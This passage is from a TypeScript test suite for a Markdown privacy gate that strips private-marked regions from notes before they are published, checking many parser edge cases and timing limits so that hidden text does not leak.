			const benignTwoCurrencyPrivate = ['%%private costs $5 and $10', '%% `inline code`'].join('\n');
			const benignTwoCurrRes = evaluatePrivacyGate('n.md', benignTwoCurrencyPrivate, gate);
			expect(benignTwoCurrRes.allowed).toBe(true);
			expect(benignTwoCurrRes.strippedBlockCount).toBe(1);
			expect(benignTwoCurrRes.transformedContent).not.toContain('$5');

			// 54A1-5: backslash before non-punctuation letter does not hide a bare GFM URL crossing close
			const backslashBareUrlCrossClose = '%%private \\http://a.co/x%%` %%private` SECRET `%%`';
			expect(evaluatePrivacyGate('n.md', backslashBareUrlCrossClose, gate).allowed).toBe(false);

			// 54A1-6: repeated `<!--`, `<?`, `<![CDATA[`, `<!A` openers before post-close terminator stay strictly O(N)
			const stressCommentOpeners = `%%private ${'<!-- '.repeat(8000)}\n%% --> \`tail\``;
			const stressPiOpeners = `%%private ${'<? '.repeat(8000)}\n%% ?> \`tail\``;
			const stressCdataOpeners = `%%private ${'<![CDATA[ '.repeat(8000)}\n%% ]]> \`tail\``;
			const stressDeclOpeners = `%%private ${'<!A '.repeat(8000)}\n%% > \`tail\``;
			const stressT0 = Date.now();
			expect(evaluatePrivacyGate('n.md', stressCommentOpeners, gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', stressPiOpeners, gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', stressCdataOpeners, gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', stressDeclOpeners, gate).allowed).toBe(true);
			expect(Date.now() - stressT0).toBeLessThan(500);

			// 55A1-1: non-paragraph lines (setext underline, HTML block, bare list marker) never reopen privateParaOpen to hide `2. ``` `
			const setextThenTwoFence = [
				'%%private',
				'Title',
				'===',
				'2. ```',
				'   x %% note',
				'   ```',
				'   SECRET',
				'   %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', setextThenTwoFence, gate).allowed).toBe(false);

			const htmlCommentThenTwoFence = [
				'%%private',
				'<!-- c -->',
				'2. ```',
				'   x %% note',
				'   ```',
				'   SECRET',
				'   %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', htmlCommentThenTwoFence, gate).allowed).toBe(false);

			const bareListThenTwoFence = [
				'%%private',
				'',
				'-',
				'2. ```',
				'   x %% note',
				'   ```',
				'   SECRET',
				'   %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', bareListThenTwoFence, gate).allowed).toBe(false);

			// 55A1-2: HTML blocks opened inside private regions (`<pre>`, multi-line `<!-- ... -->`) fail closed on inner fence delimiters
			const preHtmlBlockFenceFlip = [
				'%%private',
				'<pre>',
				'```',
				'</pre>',
				'```',
				'x %% note',
				'```',
				'SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', preHtmlBlockFenceFlip, gate).allowed).toBe(false);

			const multilineCommentFenceFlip = [
				'%%private',
				'<!--',
				'```',
				'-->',
				'```',
				'x %% note',
				'```',
				'SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', multilineCommentFenceFlip, gate).allowed).toBe(false);

			// 55A1-3: 4+ columns before `>` fails closed on private fence openers/closers (indented code, pseudo-fence, and list+quote)
			const indentedQuoteFenceFlip = [
				'%%private',
				'',
				'    > ```',
				'> ```',
				'> x %% note',
				'> ```',
				'> SECRET',
				'> %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', indentedQuoteFenceFlip, gate).allowed).toBe(false);

			const pseudoQuoteFenceFlip = [
				'%%private',
				'      > ```',
				'> ```',
				'> x %% note',
				'> ```',
				'> SECRET',
				'> %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoQuoteFenceFlip, gate).allowed).toBe(false);

			const indentedListQuoteFenceFlip = [
				'%%private',
				'',
				'    - > ```',
				'- > ```',
				'> x %% note',
				'> ```',
				'> SECRET',
				'> %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', indentedListQuoteFenceFlip, gate).allowed).toBe(false);

			// 55A1-4: quoted blank line (`>`) inside a pseudo-fence resets privateParaOpen and stale base indent
			const quotedBlankInPseudoFence = [
				'> - item %%private a',
				'>         ```',
				'>',
				'>         ```',
				'> b ` %% note',
				'> 2. c ` tail',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quotedBlankInPseudoFence, gate).allowed).toBe(false);

			// 56A1-1: private HTML block crossing close marker fails closed for Type 6/7 (next-line fence) and Type 1-5 (across blank),
			// while single-line closed `<!-- c --> %%` remains allowed
			const privateDivCrossCloseFence = [
				'%%private',
				'<div>',
				'%%',
				'```',
				'</div>',
				'',
				'%%private',
				'SECRET',
				'%%',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateDivCrossCloseFence, gate).allowed).toBe(false);

			const privatePreCrossCloseBlankFence = [
				'%%private',
				'<pre>',
				'%%',
				'',
				'```',
				'</pre>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privatePreCrossCloseBlankFence, gate).allowed).toBe(false);

			const benignClosedCommentSameLine = ['%%private', '<!-- c --> %%', '', 'Public note'].join('\n');
			const benignClosedCommentRes = evaluatePrivacyGate('n.md', benignClosedCommentSameLine, gate);
			expect(benignClosedCommentRes.allowed).toBe(true);
			expect(benignClosedCommentRes.strippedBlockCount).toBe(1);

			// 56A1-2: GFM tables inside private regions close privateParaOpen so following `2. ``` ` or Type 7 `<x>` is not hidden
			const gfmTableThenTwoFence = [
				'%%private',
				'',
				'| a | b |',
				'| - | - |',
				'2. ```',
				'   %%',
				'   SECRET',
				'   ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', gfmTableThenTwoFence, gate).allowed).toBe(false);

			const gfmTableThenType7HtmlFence = [
				'%%private',
				'',
				'| a | b |',
				'| - | - |',
				'<x>',
				'```',
				'',
				'```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', gfmTableThenType7HtmlFence, gate).allowed).toBe(false);

			// 56A1-3: tab columns after `>` preserve leftover indent for overflow and container-exit checks
			const quoteTabOverflowFence = [
				'%%private',
				'',
				'>\t  > ```',
				'> > ```',
				'> > %% note %%',
				'> > SECRET',
				'> > ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quoteTabOverflowFence, gate).allowed).toBe(false);

			const quoteTabListPreExit = [
				'%%private',
				'',
				'> - <pre>',
				'>\t```',
				'>\t</pre>',
				'>\t```',
				'>\t%% note %%',
				'>\tSECRET',
				'>\t```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quoteTabListPreExit, gate).allowed).toBe(false);

			// 56A1-4: footnote definition `[^1]:` opening a fence or HTML block inside private region fails closed
			const footnoteFenceInPrivate = [
				'%%private',
				'',
				'[^1]: ```',
				'    %% note %%',
				'',
				'    SECRET',
				'    ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnoteFenceInPrivate, gate).allowed).toBe(false);

			const footnoteIndentedPreInPrivate = [
				'%%private',
				'',
				'[^1]: note',
				'    <pre>',
				'    ```',
				'    </pre>',
				'    ```',
				'    %% note %%',
				'    SECRET',
				'    ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnoteIndentedPreInPrivate, gate).allowed).toBe(false);

			// 56A1-5: Type 4 HTML declaration end condition `>` tests lineStrip.rest on opening line (ignores list+quote `>`)
			const listQuoteDeclHtmlBlock = [
				'%%private',
				'',
				'- > <!X',
				'  > ```',
				'  > >',
				'  > ```',
				'  > %% note %%',
				'  > SECRET',
				'  > ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listQuoteDeclHtmlBlock, gate).allowed).toBe(false);

			// 57A1-1: blockquoted GFM tables keep table state on delimiter row so following `> 2. ``` ` is not hidden
			const quotedGfmTableTwoFence = [
				'> %%private',
				'>',
				'> |a|b|',
				'> |-|-|',
				'> 2. ```',
				'>    %%',
				'>    SECRET',
				'>    ```',
				'> %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quotedGfmTableTwoFence, gate).allowed).toBe(false);

			// 57A1-2: list-marker header `- |a|b|` strips container prefix before counting table cells
			const listMarkerGfmTableTwoFence = [
				'%%private',
				'- |a|b|',
				'  |-|-|',
				'  2. ```',
				'     %% note %%',
				'     SECRET',
				'     ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listMarkerGfmTableTwoFence, gate).allowed).toBe(false);

			// 57A1-3: outer GFM table inherited as table state (not open paragraph) on private open
			const outerGfmTableThenPrivateTwoFence = [
				'|a|b|',
				'|-|-|',
				'%%private',
				'2. ```',
				'   %%',
				'   SECRET',
				'   ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerGfmTableThenPrivateTwoFence, gate).allowed).toBe(false);

			// 57A1-4: footnote definition gets 4-col base indent and interrupts open paragraphs
			const footnoteNoteThenTwoFence = [
				'%%private',
				'',
				'[^1]: note',
				'2. ```',
				'   %%',
				'   SECRET',
				'   ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnoteNoteThenTwoFence, gate).allowed).toBe(false);

			const paraInterruptedByEmptyFootnoteThenTwoFence = [
				'%%private',
				'text',
				'[^1]:',
				'2. ```',
				'   %%',
				'   SECRET',
				'   ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', paraInterruptedByEmptyFootnoteThenTwoFence, gate).allowed).toBe(false);

			// 57A1-5: HTML behind nested list/quote container on footnote first line fails closed
			const footnoteListPre = [
				'%%private',
				'',
				'[^1]: - <pre>',
				'      %% note %%',
				'      SECRET',
				'      </pre>',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnoteListPre, gate).allowed).toBe(false);

			const footnoteQuotePre = [
				'%%private',
				'',
				'[^1]: > <pre>',
				'      > %% note %%',
				'      > SECRET',
				'      > </pre>',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnoteQuotePre, gate).allowed).toBe(false);

			// 57A1-6: HTML block at 4+ columns inside list item after blank line is tracked and fails closed
			const listIndentedPreAfterBlank = [
				'%%private',
				'- a',
				'  - b',
				'',
				'    <pre>',
				'    %% note %%',
				'    SECRET',
				'    </pre>',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listIndentedPreAfterBlank, gate).allowed).toBe(false);

			// 57A1-7: empty list item after `>\t-` computes exact column-aware indent (4) so 7-col fence is recognized
			const quoteTabEmptyListFence = [
				'>\t-',
				'>\t     ```',
				'>\t     %%private sample %%',
				'>\t     ```',
			].join('\n');
			const quoteTabEmptyListRes = evaluatePrivacyGate('n.md', quoteTabEmptyListFence, gate);
			expect(quoteTabEmptyListRes.allowed).toBe(false);
			expect(quoteTabEmptyListRes.transformedContent).toContain('%%private sample %%');

			// 58A1-1: blank quoted line `>` terminates a private GFM table so subsequent paragraph ticks are tracked
			const quotedBlankEndsPrivateTable = [
				'%%private',
				'> | a | b |',
				'> |---|---|',
				'>',
				'> start `code',
				'> foo %% bar %% baz` SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quotedBlankEndsPrivateTable, gate).allowed).toBe(false);

			// 58A1-2: indented paragraphs inside private lists, private footnotes, outer footnotes, and after lazy footnote continuations
			const privateListIndentedParaTick = [
				'%%private',
				'- item',
				'',
				'    start `code',
				'    foo %% bar %% baz` SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateListIndentedParaTick, gate).allowed).toBe(false);

			const privateFootnoteIndentedParaTick = [
				'%%private',
				'[^1]: def',
				'',
				'    start `code',
				'    foo %% bar %% baz` SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateFootnoteIndentedParaTick, gate).allowed).toBe(false);

			const outerFootnoteIndentedParaTick = [
				'[^1]: def',
				'',
				'    note %%private start `code',
				'    foo %% bar %% baz` SECRET',
				'    %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerFootnoteIndentedParaTick, gate).allowed).toBe(false);

			const outerFootnoteLazyThenIndentedParaTick = [
				'[^1]: def',
				'lazy continuation',
				'',
				'    note %%private start `code',
				'    foo %% bar %% baz` SECRET',
				'    %%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerFootnoteLazyThenIndentedParaTick, gate).allowed).toBe(false);

			// 58A1-3: ending an outer GFM table inside a private region clears inOuterGfmTable
			const outerTableEndedInPrivate = [
				'| a | b |',
				'|---|---|',
				'| 1 | 2 | %%private x',
				'# heading',
				'hidden %%',
				'note %%private start `code',
				'foo %% bar %% baz` SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerTableEndedInPrivate, gate).allowed).toBe(false);

			// 58A1-4: raw source header cell count (`%%private | a | b |` = 3 vs 2) prevents bogus table mode
			const privatePrefixHeaderMismatch = [
				'%%private | a | b |',
				'|---|---|',
				'start `code',
				'foo %% bar %% baz` SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privatePrefixHeaderMismatch, gate).allowed).toBe(false);

			// 58A1-5: top-level 4-space indented `<pre>` is indented code (not HTML block), so following paragraph tick is tracked
			const indentedCodePreNotHtmlBlock = [
				'%%private',
				'',
				'    <pre>',
				'start `code </pre>',
				'foo %% bar %% baz` SECRET',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', indentedCodePreNotHtmlBlock, gate).allowed).toBe(false);

			// 59A1-1: private HTML block records its container indent so outdented lines exit it
			const privateHtmlExitsList = [
				'%%private',
				'- <pre>',
				'foo ` bar',
				'</pre>',
				'%%',
				'`%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateHtmlExitsList, gate).allowed).toBe(false);

			// 59A1-2: indented code line (indent >= base + 4) ends private and outer GFM tables
			const indentedCodeEndsPrivateTable = [
				'%%private',
				'',
				'| a | b |',
				'|---|---|',
				'    code',
				'foo ` bar',
				'%%',
				'`%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', indentedCodeEndsPrivateTable, gate).allowed).toBe(false);

			// 59A1-3: multi-container list frames (`- > q`, `- - a`, `-     code`) preserve outer list indent
			const listQuotePreservesOuterList = [
				'%%private',
				'- > q',
				'',
				'    foo ` bar',
				'%%',
				'`%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listQuotePreservesOuterList, gate).allowed).toBe(false);

			const nestedListPreservesOuterList = [
				'%%private',
				'- - a',
				'',
				'  b',
				'',
				'     foo ` bar',
				'%%',
				'`%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', nestedListPreservesOuterList, gate).allowed).toBe(false);

			const fiveSpaceListMarkerUsesMarkerPlusOne = [
				'%%private',
				'-     code',
				'',
				'     foo ` bar',
				'%%',
				'`%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fiveSpaceListMarkerUsesMarkerPlusOne, gate).allowed).toBe(false);

			// 59A1-4: empty quoted list item is popped on blank quoted line `>`
			const emptyQuotedListPoppedOnBlankQuote = [
				'%%private',
				'> -',
				'>',
				'>     <pre>',
				'>   foo ` bar',
				'>   </pre>',
				'> %%',
				'> `%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', emptyQuotedListPoppedOnBlankQuote, gate).allowed).toBe(false);

			// 59A1-5: same-line close inside a list inherits container indent so unindented `===` does not cut scope
			const sameLineCloseListSetext = [
				'%%private',
				'- a',
				'',
				'  foo ` bar %%',
				'===',
				'`%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', sameLineCloseListSetext, gate).allowed).toBe(false);

			// 59A1-6: quote with >= 4 leading columns inside a list containing an HTML block start fails closed
			const listNestedQuoteHtmlBlock = [
				'- a',
				'',
				'    > %%private',
				'    > <pre>',
				'    > %%',
				'    > `%%private` secret `%%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listNestedQuoteHtmlBlock, gate).allowed).toBe(false);

			// 60A1-1: outer indented code with list marker (`-     code`, `    - foo`) or indented `>` (`    > foo`) never shields private block via Type 7 desync
			for (const firstLine of ['-     code', '    - foo', '    > foo']) {
				const doc = [firstLine, '<b>', '```', '%%private', 'SECRET', '%%', '```'].join('\n');
				const res = evaluatePrivacyGate('n.md', doc, gate);
				expect(!res.allowed || !res.transformedContent.includes('SECRET')).toBe(true);
			}

			// 60A1-2: outer footnote whose first line is a non-paragraph block (`# Title`) never opens an outer paragraph
			const outerFootnoteHeadingType7 = ['[^1]: # Title', '<b>', '```', '%%private', 'SECRET', '%%', '```'].join('\n');
			const fnHeadingRes = evaluatePrivacyGate('n.md', outerFootnoteHeadingType7, gate);
			expect(!fnHeadingRes.allowed || !fnHeadingRes.transformedContent.includes('SECRET')).toBe(true);

			// 60A1-3: private-mode quote-indent overflow (`    > foo`) and footnote heading (`[^1]: # h`) fail closed on subsequent fence with private markers
			for (const lead of ['    > foo', '[^1]: # h']) {
				const doc = ['%%private', '', lead, '<b>', 'x %%', '```', '%%private', 'SECRET', '%%', '```'].join('\n');
				const res = evaluatePrivacyGate('n.md', doc, gate);
				expect(!res.allowed || !res.transformedContent.includes('SECRET')).toBe(true);
			}

			// 60A1-4: private HTML block inside `- > <div>` exits when enclosing list item ends on top-level `> x %% \`k\``
			const listQuoteDivExitsOnTopQuote = ['%%private', '', '- > <div>', '> x %% `k`'].join('\n');
			const listQuoteDivRes = evaluatePrivacyGate('n.md', listQuoteDivExitsOnTopQuote, gate);
			expect(listQuoteDivRes.allowed).toBe(true);
			expect(listQuoteDivRes.strippedBlockCount).toBe(1);

			// 60A1 valid controls: normal `- item` + top-level fence, wide-list `    > quote`, and `[^1]: text` + normal fence
			const validListFence = ['- item', '```', '%%private example %%', '```'].join('\n');
			const validListFenceRes = evaluatePrivacyGate('n.md', validListFence, gate);
			expect(validListFenceRes.allowed).toBe(true);
			expect(validListFenceRes.transformedContent).toContain('%%private example %%');

			const validWideListQuote = ['10. item', '', '    > quote', '', '%%private', 'secret', '%%'].join('\n');
			const validWideListQuoteRes = evaluatePrivacyGate('n.md', validWideListQuote, gate);
			expect(validWideListQuoteRes.allowed).toBe(true);
			expect(validWideListQuoteRes.strippedBlockCount).toBe(1);
			expect(validWideListQuoteRes.transformedContent).not.toContain('secret');

			const validFootnoteFence = ['[^1]: text', '```', '%%private example %%', '```'].join('\n');
			const validFootnoteFenceRes = evaluatePrivacyGate('n.md', validFootnoteFence, gate);
			expect(validFootnoteFenceRes.allowed).toBe(true);
			expect(validFootnoteFenceRes.transformedContent).toContain('%%private example %%');

			// 61A1-1: outer HTML blocks inside footnotes (inline on definition line, separate 4-space line, and wide list item inside footnote) fail closed on backtick-wrapped private markers
			const fnInlineDiv = ['[^1]: <div>', '    `<!-- gitweave:private -->` secret', '    </div>'].join('\n');
			expect(evaluatePrivacyGate('n.md', fnInlineDiv, gate).allowed).toBe(false);

			const fnSeparateDiv = [
				'[^1]: note',
				'',
				'    <div>',
				'    `<!-- gitweave:private -->` secret',
				'    </div>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fnSeparateDiv, gate).allowed).toBe(false);

			const fnWideListDiv = [
				'[^1]: 10. item',
				'',
				'        <div>',
				'        `<!-- gitweave:private -->` secret',
				'        </div>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fnWideListDiv, gate).allowed).toBe(false);

			// 61A1-1 control without footnote: plain HTML block with backtick-wrapped private marker also blocks
			const plainDivControl = ['<div>', '`<!-- gitweave:private -->` secret', '</div>'].join('\n');
			expect(evaluatePrivacyGate('n.md', plainDivControl, gate).allowed).toBe(false);

			// 61A1-1 valid control: Type 1 HTML block closing on footnote definition line does not falsely block subsequent code span
			const fnClosedPreControl = [
				'[^1]: <pre>done</pre>',
				'    `<!-- gitweave:private -->` example `<!-- /gitweave:private -->`',
			].join('\n');
			const fnClosedPreRes = evaluatePrivacyGate('n.md', fnClosedPreControl, gate);
			expect(fnClosedPreRes.allowed).toBe(true);
			expect(fnClosedPreRes.strippedBlockCount).toBe(0);

			// 61A1-2: footnote starting with empty blockquote (`[^1]: >`) or trailing-space empty list item (`[^1]: - `) leaves paragraph closed so Type 7 HTML block starts
			for (const fnLead of ['[^1]: >', '[^1]: - ']) {
				const fnEmptyContainerType7 = [
					fnLead,
					'<span>',
					'`<!-- gitweave:private -->` secret',
					'</span>',
				].join('\n');
				expect(evaluatePrivacyGate('n.md', fnEmptyContainerType7, gate).allowed).toBe(false);
			}

			// 61A1-2 control without footnote: plain empty blockquote + Type 7 HTML block also blocks
			const plainEmptyQuoteType7 = ['>', '<span>', '`<!-- gitweave:private -->` secret', '</span>'].join('\n');
			expect(evaluatePrivacyGate('n.md', plainEmptyQuoteType7, gate).allowed).toBe(false);

			// 61A1-2 valid control: empty footnote definition `[^1]:` followed by top-level fence keeps example literal
			const emptyFootnoteValidFence = ['[^1]:', '```', '%%private example %%', '```'].join('\n');
			const emptyFnFenceRes = evaluatePrivacyGate('n.md', emptyFootnoteValidFence, gate);
			expect(emptyFnFenceRes.allowed).toBe(true);
			expect(emptyFnFenceRes.transformedContent).toContain('%%private example %%');

			// 62A1P1-1: U+2028/U+2029 inside frontmatter never creates a false closing `---` (fails closed)
			const u2028FalseClose = '---\ntitle: a\u2028---\nprivate: true\n---\nsecret';
			expect(evaluatePrivacyGate('n.md', u2028FalseClose, gate).allowed).toBe(false);
			const u2028CommentKey = '---\n# x\u2028private: true\n---\nsecret';
			expect(evaluatePrivacyGate('n.md', u2028CommentKey, gate).allowed).toBe(false);
			const u2028SafeBody = '---\ntitle: safe\n---\nbody with \u2028 ok';
			expect(evaluatePrivacyGate('n.md', u2028SafeBody, gate).allowed).toBe(true);

			// 62A1P1-2: YAML root merge key `<<` fails closed
			const yamlMergeInline = '---\n<<: {private: true}\ntitle: x\n---\nsecret';
			expect(evaluatePrivacyGate('n.md', yamlMergeInline, gate).allowed).toBe(false);
			const yamlMergeAlias = '---\nbase: &b {private: true}\n<<: *b\n---\nsecret';
			expect(evaluatePrivacyGate('n.md', yamlMergeAlias, gate).allowed).toBe(false);

			// 62A1P1-3: backslash before line ending in multi-line reference link label preserves backtick ambiguity
			const refLabelBackslashEol = [
				'[a][x\\',
				'`y] text `<!-- gitweave:private -->` secret',
				'[x\\',
				'`y]: /u',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', refLabelBackslashEol, gate).allowed).toBe(false);

			// 62A1P1-4/5/6 & 62A1P2-10: linear-time behavior on adversarial whitespace/backslashes/deep nesting
			{
				const t0 = Date.now();
				const advDelim = `foo\n:-${' '.repeat(40000)}x\n%%private\ns\n%%`;
				expect(evaluatePrivacyGate('n.md', advDelim, gate).allowed).toBe(true);

				const advRow = `a${' '.repeat(40000)}b\n:-:\n%%private\ns\n%%`;
				expect(evaluatePrivacyGate('n.md', advRow, gate).allowed).toBe(true);

				const advUnclosed = `---\n"${'\\'.repeat(40000)}`;
				expect(evaluatePrivacyGate('n.md', advUnclosed, gate).allowed).toBe(true);

				const advIndentComment = `---\na:\n  b${' '.repeat(40000)}c\n---\nbody`;
				expect(evaluatePrivacyGate('n.md', advIndentComment, gate).allowed).toBe(true);

				const deepListsWithPrivate = `${'- '.repeat(1000)}x\n${'y\n'.repeat(200)}%%private\ns\n%%`;
				expect(evaluatePrivacyGate('n.md', deepListsWithPrivate, gate).allowed).toBe(false);

				const deepListsNoPrivate = `${'- '.repeat(1000)}x\n${'y\n'.repeat(200)}`;
				expect(evaluatePrivacyGate('n.md', deepListsNoPrivate, gate).allowed).toBe(true);

				expect(Date.now() - t0).toBeLessThan(3000);
			}

			// 62A1P1-7: YAML tag/anchor inside flow collection preserves quoted scalar parsing
			const yamlFlowTag = '---\naliases: [!!str "a]b"]\n---\nbody';
			expect(evaluatePrivacyGate('n.md', yamlFlowTag, gate).allowed).toBe(true);

			// 62A1P2-1..9: shared Type 7 vs column-0 fence privacy leak regressions
			const tailLines = ['```', '%%private', 'SECRET_62', '%%', '```'];
			const assertProtected62 = (doc: string) => {
				const res = evaluatePrivacyGate('n.md', doc, gate);
				expect(!res.allowed || !res.transformedContent.includes('SECRET_62')).toBe(true);
			};

			// 62A1P2-1: spaced thematic breaks `* * *` and `- - -` are not parsed as nested list items
			assertProtected62(['* * *', '<a>', ...tailLines].join('\n'));
			assertProtected62(['- - -', '<a>', ...tailLines].join('\n'));

			// 62A1P2-2: nested empty list items (`- -` and `- - `) preserve outer list frames
			assertProtected62(['- -', '<a>', ...tailLines].join('\n'));
			assertProtected62(['- - ', '', '    x', '  <a>', '```', 'y', '', ...tailLines].join('\n'));

			// 62A1P2-3: Type 7 HTML block inside a container interrupting a paragraph
			assertProtected62(['para', '- <a>', '<b>', ...tailLines].join('\n'));

			// 62A1P2-4: enclosing list item indent measured relative to deepest enclosing container
			assertProtected62(['- a', '  - b', '    - c', '    # h', '<a>', ...tailLines].join('\n'));
			assertProtected62(['- a', '  - b', '    - c', '    ---', '<a>', ...tailLines].join('\n'));
			assertProtected62(['- a', '  - b', '    - c', '    <div>', '<a>', ...tailLines].join('\n'));

			// 62A1P2-5: footnote nested list/quote paragraph base & HTML base
			assertProtected62(['[^1]: - - a', '        ===', '<a>', ...tailLines].join('\n'));

			// 62A1P2-6: empty footnote list item with trailing space pops on blank line
			assertProtected62(['[^1]: - ', '', '        text', '<a>', ...tailLines].join('\n'));

			// 62A1P2-7: GFM table rows (body and header) do not match inline constructs across rows
			assertProtected62(['| x | y |', '| --- | --- |', '| `a | b |', '<a>', '`', ...tailLines].join('\n'));
			assertProtected62(['| `a | b |', '| --- | --- |', '<a>', '`', ...tailLines].join('\n'));

			// 62A1P2-8: lines consumed by multi-line code span/HTML tag still populate outerParaLines
			assertProtected62(
				['[foo]: /url "title `a', 'b`"', '===', '<a>', '```', 'x', '', ...tailLines].join('\n'),
			);

			// 62A1P2-9: stripped-since-blank persists across non-blank lines (`===`) to Type 7 guard
			assertProtected62(['%%private s%%', '===', '<a>', ...tailLines].join('\n'));

			// 62A1P2 valid control: genuine paragraph + `<a>` continuation + top-level fence keeps example literal
			const validParaType7Fence = ['para', '<a>', '```', '%%private example %%', '```'].join('\n');
			const validParaType7Res = evaluatePrivacyGate('n.md', validParaType7Fence, gate);
			expect(validParaType7Res.allowed).toBe(true);
			expect(validParaType7Res.transformedContent).toContain('%%private example %%');

			// 63A1P1-1: separator-only line (U+2028) or NBSP-only line in unclosed frontmatter fails closed
			expect(evaluatePrivacyGate('n.md', '---\ntitle: x\n\u2028\nprivate: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ntitle: x\n\u00a0\nprivate: true\nbody', gate).allowed).toBe(false);

			// 63A1P1-2: apostrophe or inch mark before escaped gate key in unclosed frontmatter fails closed
			expect(
				evaluatePrivacyGate('n.md', '---\n{note: it\'s, "pri\\u0076ate": true}\nbody', gate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n{size: 5", "pri\\u0076ate": true}\nbody', gate).allowed,
			).toBe(false);

			// 63A1P1-3: compact `publish:true` and trailing-comma `publish: true,` do not satisfy requirePublishFrontmatter
			const publishGate = { ...gate, requirePublishFrontmatter: true };
			expect(evaluatePrivacyGate('n.md', '---\npublish:true\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\npublish: true,\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\npublish: true\n---\nbody', publishGate).allowed).toBe(true);

			// 63A1P1-4: closed `$x$` inside private block is not reused as opener to cross later code span; real crossing still blocks
			const closedPrivateMath = 'intro %%private $x$ %% `code` costs $5';
			const closedPrivateMathRes = evaluatePrivacyGate('n.md', closedPrivateMath, gate);
			expect(closedPrivateMathRes.allowed).toBe(true);
			expect(closedPrivateMathRes.strippedBlockCount).toBe(1);
			const crossingPrivateMath = 'intro %%private $5 and $x %% `code` $';
			expect(evaluatePrivacyGate('n.md', crossingPrivateMath, gate).allowed).toBe(false);

			// 63A1P1-5 & 63A1P1-6: explicit `?` key in YAML flow map and second `#` inline comment stripping
			expect(evaluatePrivacyGate('n.md', '---\ntags: {? "a, b}" : c}\n---\nbody', gate).allowed).toBe(true);
			expect(parseFrontmatter('---\ntitle: C#dev # note\n---\nbody').properties.title).toBe('C#dev');

			// 63A1P2-1..3: unmatched blockquote enclosing indent, blank line closing quote-nested lists/footnotes, and list markers after unmatched blockquote
			const htmlTail = ['```', '<!--gitweave:private-->SECRET_63<!--/gitweave:private-->', '```'];
			const assertProtected63 = (doc: string) => {
				const res = evaluatePrivacyGate('n.md', doc, gate);
				expect(!res.allowed || !res.transformedContent.includes('SECRET_63')).toBe(true);
			};
			assertProtected63(['-   > para', '    # heading', '<span>', ...htmlTail].join('\n'));
			assertProtected63(['[^1]: > para', '    # heading', '<span>', ...htmlTail].join('\n'));
			assertProtected63(['> - a', '', '>      code', '<span>', ...htmlTail].join('\n'));
			assertProtected63(['> para', '*', '<span>', ...htmlTail].join('\n'));
			assertProtected63(['> para', '2. # h', '<span>', ...htmlTail].join('\n'));

			// 63A1P2-4: footnote definition line table header & ATX heading strip `[^1]:` in computeParagraphScopeEnd (no false over-blocking)
			const fnTableHeaderRes = evaluatePrivacyGate(
				'n.md',
				[
					'[^1]: | `a | b |',
					'    | --- | --- |',
					'    | c | <!--gitweave:private-->S<!--/gitweave:private-->` |',
				].join('\n'),
				gate,
			);
			expect(fnTableHeaderRes.allowed).toBe(true);
			expect(fnTableHeaderRes.strippedBlockCount).toBe(1);
			expect(fnTableHeaderRes.transformedContent).not.toContain('S');

			const fnAtxHeadingRes = evaluatePrivacyGate(
				'n.md',
				['[^1]: # h `a', '    <!--gitweave:private-->S<!--/gitweave:private--> ` b'].join('\n'),
				gate,
			);
